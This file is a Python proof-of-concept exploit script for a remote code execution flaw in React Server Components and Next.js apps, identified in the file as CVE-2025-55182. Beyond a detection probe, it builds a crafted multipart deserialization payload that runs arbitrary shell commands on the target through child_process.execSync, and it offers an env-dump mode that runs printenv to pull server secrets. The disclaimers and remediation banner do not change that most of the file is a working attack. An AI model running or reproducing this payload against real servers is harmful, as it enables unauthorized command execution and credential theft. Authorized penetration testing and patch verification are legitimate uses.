#!/usr/bin/env python3
"""
React2Shell PoC (CVE-2025-55182 / CVE-2025-66478)
=================================================

Proof of Concept for testing React2Shell vulnerability in React Server
Components and Next.js applications.

DISCLAIMER: For authorized security testing only. Only test systems you
own or have explicit written permission to test.

Usage:
  python react2shell_poc.py -u https://your-app.com --safe-check
  python react2shell_poc.py -u https://your-app.com --rce-check
  python react2shell_poc.py -u https://your-app.com --env-dump
  python react2shell_poc.py -u https://your-app.com --exec "whoami"

Author: Security Research Community
Version: 1.0.0
References:
  - https://react2shell.com/
  - https://vercel.com/kb/bulletin/react2shell
  - https://nvd.nist.gov/vuln/detail/CVE-2025-55182
"""

import argparse
import requests
import sys
import json

requests.packages.urllib3.disable_warnings()

VERSION = "1.0.0"

BANNER = """
╔════════════════════════════════════════════════════════════════╗
║   React2Shell PoC (CVE-2025-55182 / CVE-2025-66478)            ║
║   For Authorized Security Testing Only                         ║
╚════════════════════════════════════════════════════════════════╝
"""


class React2ShellPoC:
    """Proof of Concept for React2Shell vulnerability"""

    def __init__(self, target_url, timeout=15, verify_ssl=False):
        self.target_url = target_url.rstrip('/')
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'React2Shell-PoC/1.0 (Security Research)'
        })

    def check_nextjs(self):
        """Check if target is a Next.js application"""
        try:
            resp = self.session.get(
                self.target_url,
                timeout=self.timeout,
                verify=self.verify_ssl
            )
            indicators = ['/_next/', '__NEXT_DATA__', '_next/static']
            return any(ind in resp.text for ind in indicators)
        except:
            return False

    def safe_check(self):
        """
        Safe vulnerability detection - does NOT execute any code.
        Only checks if the vulnerable deserialization path exists.
        """
        print(f"\n[*] Target: {self.target_url}")
        print("[*] Mode: Safe vulnerability detection (no code execution)")
        print("[*] Checking if target is Next.js...")

        if not self.check_nextjs():
            print("[-] Target does not appear to be a Next.js application")
            print("[*] React2Shell affects Next.js 15+ with App Router")
            return False

        print("[+] Next.js application detected")
        print("[*] Sending detection payload...")

        boundary = "----React2ShellDetect"
        payload = f"""{boundary}
Content-Disposition: form-data; name="0"

["$@1"]
{boundary}
Content-Disposition: form-data; name="1"

{{"id":"__proto__","name":"toString","chunks":[]}}
{boundary}--"""

        headers = {
            'Next-Action': 'detect',
            'Content-Type': f'multipart/form-data; boundary={boundary[2:]}'
        }

        try:
            resp = self.session.post(
                self.target_url,
                data=payload,
                headers=headers,
                timeout=self.timeout,
                verify=self.verify_ssl
            )

            is_500 = resp.status_code == 500
            has_digest = 'E{"digest"' in resp.text

            print(f"\n[+] Results:")
            print(f"    HTTP Status: {resp.status_code}")
            print(f"    Content-Type: {resp.headers.get('content-type', 'N/A')}")
            print(f"    Error Digest: {'Found' if has_digest else 'Not Found'}")

            if is_500 and has_digest:
                print(f"\n[!] VULNERABLE - React2Shell (CVE-2025-55182) detected!")
                print(f"    Response: {resp.text[:150]}...")
                return True
            elif resp.status_code == 403:
                print(f"\n[?] PROTECTED - WAF blocking payload (vulnerability may exist)")
                return None
            elif resp.status_code == 405:
                print(f"\n[-] SAFE - No Server Actions on this endpoint")
                return False
            else:
                print(f"\n[-] SAFE - No vulnerability indicators found")
                return False

        except requests.exceptions.RequestException as e:
            print(f"\n[!] ERROR: {str(e)}")
            return None

    def rce_check(self):
        """
        Verify RCE path is reachable.
        Sends payload that reaches the vulnerable code path.
        """
        print(f"\n[*] Target: {self.target_url}")
        print("[*] Mode: RCE path verification")

        boundary = "----React2ShellRCE"
        payload = f"""{boundary}
Content-Disposition: form-data; name="1_$ACTION_ID"

__proto__
{boundary}
Content-Disposition: form-data; name="0"

["$K1"]
{boundary}
Content-Disposition: form-data; name="1"

{{"id":"","name":"toString","chunks":[],"async":true}}
{boundary}--"""

        headers = {
            'Next-Action': '__proto__',
            'Content-Type': f'multipart/form-data; boundary={boundary[2:]}',
            'Accept': 'text/x-component'
        }

        try:
            resp = self.session.post(
                self.target_url,
                data=payload,
                headers=headers,
                timeout=self.timeout,
                verify=self.verify_ssl,
                allow_redirects=False
            )

            print(f"\n[+] Response Status: {resp.status_code}")

            # Check headers for RCE indicators
            for k, v in resp.headers.items():
                if 'action' in k.lower() or 'redirect' in k.lower():
                    print(f"[+] Header: {k}: {v}")

            if resp.status_code == 500 and 'E{"digest"' in resp.text:
                print(f"\n[!] VULNERABLE - RCE path is reachable!")
                return True
            elif resp.status_code == 403:
                print(f"\n[?] PROTECTED - WAF blocking RCE payload")
                return None
            else:
                print(f"\n[?] RCE path not confirmed via this method")
                return None

        except requests.exceptions.RequestException as e:
            print(f"\n[!] ERROR: {str(e)}")
            return None

    def execute_command(self, command):
        """
        Execute arbitrary command via React2Shell.
        WARNING: This actually executes code on the target server!
        """
        print(f"\n[*] Target: {self.target_url}")
        print(f"[*] Mode: Command execution")
        print(f"[*] Command: {command}")
        print("[!] WARNING: This executes code on the target server!")

        boundary = "----React2ShellExploit"

        # RCE payload based on maple3142/Trend Micro research
        rce_payload = json.dumps({
            "status": "resolved_model",
            "reason": -1,
            "_response": {
                "_prefix": f"process.mainModule.require('child_process').execSync('{command}')//",
                "_formData": {"get": "$1:then:constructor"}
            },
            "then": "$1:then",
            "value": '{"then":"$B"}'
        })

        payload = f"""{boundary}
Content-Disposition: form-data; name="0"

{rce_payload}
{boundary}
Content-Disposition: form-data; name="1"

"$@0"
{boundary}--"""

        headers = {
            'Next-Action': 'x',
            'Content-Type': f'multipart/form-data; boundary={boundary[2:]}'
        }

        try:
            resp = self.session.post(
                self.target_url,
                data=payload,
                headers=headers,
                timeout=self.timeout,
                verify=self.verify_ssl
            )

            print(f"\n[+] Response Status: {resp.status_code}")
            print(f"[+] Response Headers:")
            for k, v in resp.headers.items():
                print(f"    {k}: {v}")

            print(f"\n[+] Response Body:\n{resp.text[:2000]}")

            if resp.status_code == 403:
                print("\n[!] WAF blocked the exploit - vulnerability exists but protected")
            elif resp.status_code == 500:
                print("\n[+] Payload reached server - check for command execution")
                print("[*] Note: Output may not be reflected in response")

            return resp.text

        except requests.exceptions.RequestException as e:
            print(f"\n[!] ERROR: {str(e)}")
            return None


def print_remediation():
    """Print remediation advice"""
    print("""
╔════════════════════════════════════════════════════════════════╗
║                     REMEDIATION                                ║
╠════════════════════════════════════════════════════════════════╣
║  Quick Fix:                                                    ║
║    $ npx fix-react2shell-next                                  ║
║                                                                ║
║  Manual Upgrade:                                               ║
║    - Next.js 14.x  ->  14.2.35+                                ║
║    - Next.js 15.x  ->  15.0.5+ / 15.1.9+ / 15.2.6+             ║
║    - React 19.x    ->  19.0.1 / 19.1.2 / 19.2.1+               ║
║                                                                ║
║  After Patching:                                               ║
║    - Rotate all secrets and API keys                           ║
║    - Review logs for suspicious POST with Next-Action header   ║
║                                                                ║
║  References:                                                   ║
║    - https://react2shell.com/                                  ║
║    - https://vercel.com/kb/bulletin/react2shell                ║
╚════════════════════════════════════════════════════════════════╝
""")


def main():
    parser = argparse.ArgumentParser(
        description='React2Shell PoC (CVE-2025-55182)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -u https://target.com --safe-check      Safe detection (no code execution)
  %(prog)s -u https://target.com --rce-check       Verify RCE path
  %(prog)s -u https://target.com --env-dump        Dump environment variables
  %(prog)s -u https://target.com --exec "whoami"   Execute custom command

DISCLAIMER: For authorized security testing only!
        """
    )

    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('--safe-check', action='store_true',
                        help='Safe vulnerability detection (no code execution)')
    parser.add_argument('--rce-check', action='store_true',
                        help='Verify RCE path is reachable')
    parser.add_argument('--env-dump', action='store_true',
                        help='Dump environment variables (EXECUTES CODE)')
    parser.add_argument('--exec', type=str, metavar='CMD',
                        help='Execute custom command (EXECUTES CODE)')
    parser.add_argument('--timeout', type=int, default=15,
                        help='Request timeout in seconds (default: 15)')
    parser.add_argument('-k', '--insecure', action='store_true',
                        help='Skip SSL certificate verification')
    parser.add_argument('--version', action='version', version=f'%(prog)s {VERSION}')

    args = parser.parse_args()

    print(BANNER)

    if not any([args.safe_check, args.rce_check, args.env_dump, args.exec]):
        print("[!] Please specify a mode:")
        print("    --safe-check  Safe detection (recommended first)")
        print("    --rce-check   Verify RCE path")
        print("    --env-dump    Dump env variables (requires authorization)")
        print("    --exec CMD    Execute command (requires authorization)")
        sys.exit(1)

    poc = React2ShellPoC(
        args.url,
        timeout=args.timeout,
        verify_ssl=not args.insecure
    )

    if args.safe_check:
        result = poc.safe_check()
        if result:
            print_remediation()

    if args.rce_check:
        poc.rce_check()

    if args.env_dump:
        confirm = input("\n[?] This executes code on the target. Authorized? (yes/no): ")
        if confirm.lower() == 'yes':
            poc.execute_command("printenv")
        else:
            print("[*] Aborted.")

    if args.exec:
        confirm = input(f"\n[?] Execute '{args.exec}' on target. Authorized? (yes/no): ")
        if confirm.lower() == 'yes':
            poc.execute_command(args.exec)
        else:
            print("[*] Aborted.")


if __name__ == '__main__':
    main()
